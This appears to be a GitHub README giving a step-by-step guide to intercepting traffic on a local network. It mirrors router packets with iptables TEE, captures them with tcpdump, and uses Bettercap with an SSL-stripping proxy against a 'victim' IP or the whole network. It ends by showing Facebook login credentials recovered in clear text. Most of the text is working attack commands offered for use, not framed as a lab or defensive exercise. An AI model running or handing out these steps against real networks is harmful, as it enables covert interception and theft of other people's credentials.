Tcpdump is a tool for command line whose main utility is to analyze the traffic that circulates through the network. It allows the user to capture and display in real time the packets transmitted and received by the network to which the computer is connected.

https://www.tcpdump.org/


Bettercap is the 'Swiss Army knife' for 802.11, BLE and Ethernet networks reconnaissance and attacks.

https://www.bettercap.org/



### A - SSH on the router with OpenWrt installed (port 22) and install `iptables-mod-tee` with the following command:
```console
opkg update
opkg install iptables-mod-tee
```
### B - Run the following iptables command to "redirect copy of each IP-packet (-s) from the interface (-o) to the ap-IP (-gateway)"
```console
iptables -A POSTROUTING -t mangle -o br-lan ! -s 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### C - Run the following command to "redirect copy of each packet by-IP (-d) from the interface (-o) to ap-IP (-gateway)"
```console
iptables -A PREROUTING -t mangle -i br-lan ! -d 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### D - Capture traffic in Wireshark with the following filter applied:
```console
(ip.src == 192.168.9.121) || (ip.dst == 192.168.9.121)
```
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wire.png)

## Capturing communication with tcpdump:
### E - SSH on the router and install "tcpdump" with the following command:
```console
opkg update
opkg install tcpdump
```
### F - Execute the following command to listen in the interface (-i) and save the information captured in a file (-w) and with details while doing it (-v).
```console
tcpdump -i any -v -w pcap.cap
```
Open the pcap.cap file with Wireshark for further analysis.

## Obtain HTTPS credentials with Bettercap and SSLstrip
### G - Installation of dependencies
```console
apt-get install build-essential ruby-dev libpcap-dev
```
### H - Clone the repository
```console
git clone https://github.com/evilsocket/bettercap
```
### I - Position ourselves in the project folder
```console
cd bettercap
```
### J - Build the gems.
```console
gem build bettercap.gemspec
```
### K - Install the gems
```console
gem install bettercap*.gem
```
### L - Open a terminal and write:
```console
bettercap
```
We should see all devices connected to our network, IP 192.168.100.251.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/better.png)

```console
bettercap -T [IP VÍCTIMA] --proxy -P POST
```

<div align="center">
  <a href="https://youtu.be/7wjA2p3Fxx0"><img src="https://github.com/pollonegro/Lan-Dropbox/blob/master/img/asas.png" alt="Youtube Video"></a>
</div>

[![Video mitmAp](https://youtu.be/7wjA2p3Fxx0/0.jpg)](https://youtu.be/7wjA2p3Fxx0)

<a href="http://www.youtube.com/watch?feature=player_embedded&v=7wjA2p3Fxx0" target="_blank"><img src="http://img.youtube.com/vi/7wjA2p3Fxx0/0.jpg" 
alt="Video mitmAp" width="240" height="180" border="10" /></a>

[![Everything Is AWESOME](https://youtu.be/7wjA2p3Fxx0/0.jpg)](https://youtu.be/7wjA2p3Fxx0-Y "Everything Is AWESOME")

<object width="425" height="350">
  <param name="movie" value="https://youtu.be/7wjA2p3Fxx0" />
  <param name="wmode" value="transparent" />
  <embed src="https://youtu.be/7wjA2p3Fxx0"
         type="application/x-shockwave-flash"
         wmode="transparent" width="425" height="350" />
</object>


In my case it would be as follows: `bettercap -T 192.168.100.251 -proxy -P POST`

If we want the attack to be made to the entire network, we simply do not specify the IP of the victim, and it will start to capture all the network traffic.
```console
bettercap -T --proxy -P POST
```

Once the victim accesses any https page (in this case Facebook).
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/face.png)

We can see the deciphered traffic, and therefore, the credentials in clear text.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/test1.png)